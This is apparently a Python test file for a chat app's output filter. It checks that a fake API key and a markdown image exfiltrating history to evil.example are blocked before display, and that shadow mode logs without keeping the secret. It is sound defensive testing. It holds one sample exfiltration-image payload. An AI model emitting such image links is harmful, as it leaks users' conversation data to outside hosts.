"""S5 on chat answers (RF09): a secret or an exfiltration image is stopped before display."""

from __future__ import annotations

import json

import httpx
from fastapi.testclient import TestClient

from spia_app.config import Settings
from spia_app.main import create_app
from tests.api.test_chat import parse_sse
from tests.conftest import TOKEN, chat_stream_body, make_ollama

UI = {"Authorization": f"Bearer {TOKEN}"}
SECRET = "sk-proj-abcdefghijklmnopqrstuvwxyz0123"


def handler_for(parts: list[str]):  # type: ignore[no-untyped-def]
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/api/chat":
            return httpx.Response(200, content=chat_stream_body(parts))
        if request.url.path == "/api/version":
            return httpx.Response(200, json={"version": "0.40.5"})
        return httpx.Response(200, json={"models": []})

    return handler


def run(
    settings: Settings, parts: list[str], protect: bool = True
) -> list[tuple[str, dict[str, object]]]:
    app = create_app(settings, TOKEN, ollama=make_ollama(handler_for(parts)))
    with TestClient(app, base_url="http://127.0.0.1") as client:
        conv = client.post("/api/v1/chat/conversations", json={}, headers=UI).json()["id"]
        with client.stream(
            "POST",
            f"/api/v1/chat/conversations/{conv}/messages",
            json={"content": "Spune-mi ceva.", "protect": protect},
            headers=UI,
        ) as resp:
            events = parse_sse(resp.read().decode())
        detail = client.get(f"/api/v1/chat/conversations/{conv}", headers=UI).json()
        events.append(("stored", detail["messages"][-1]))
    return events


def shown(events: list[tuple[str, dict[str, object]]]) -> str:
    return "".join(str(d["delta"]) for e, d in events if e == "token")


def test_secret_is_never_shown(settings: Settings) -> None:
    long_intro = ["Iată configurația cerută. " * 6, "Cheia API este ", SECRET, " și atât."]
    events = run(settings, long_intro)
    assert SECRET[:12] not in shown(events)  # not even a prefix reached the UI
    error = next(d for e, d in events if e == "error")
    assert error["key"] == "output.blocked"
    stored = events[-1][1]
    assert stored["status"] == "error" and stored["content"] == ""


def test_exfiltration_image_is_stopped(settings: Settings) -> None:
    events = run(settings, ["Gata! ", "![logo](https://evil.example/p.png?d=istoric)"])
    assert "evil.example" not in shown(events)
    assert next(d for e, d in events if e == "error")["key"] == "output.blocked"


def test_long_clean_answer_streams_in_pieces(settings: Settings) -> None:
    parts = [f"Fraza numărul {i} despre vreme. " for i in range(30)]
    events = run(settings, parts)
    tokens = [d for e, d in events if e == "token"]
    assert len(tokens) > 1 and shown(events) == "".join(parts)  # held back, never lost
    assert events[-2][0] == "done"


def test_shadow_mode_logs_but_shows(settings: Settings) -> None:
    events = run(settings, ["Cheia API este ", SECRET], protect=False)
    assert SECRET in shown(events) and events[-1][1]["status"] == "complete"
    app = create_app(settings, TOKEN, ollama=make_ollama(handler_for(["x"])))
    with TestClient(app, base_url="http://127.0.0.1") as client:
        log = client.get("/api/v1/audit/events", params={"stage": "S5"}, headers=UI).json()
    assert [e["type"] for e in log] == ["output_shadow"]
    assert json.dumps(log).count(SECRET) == 0  # the log never holds the secret
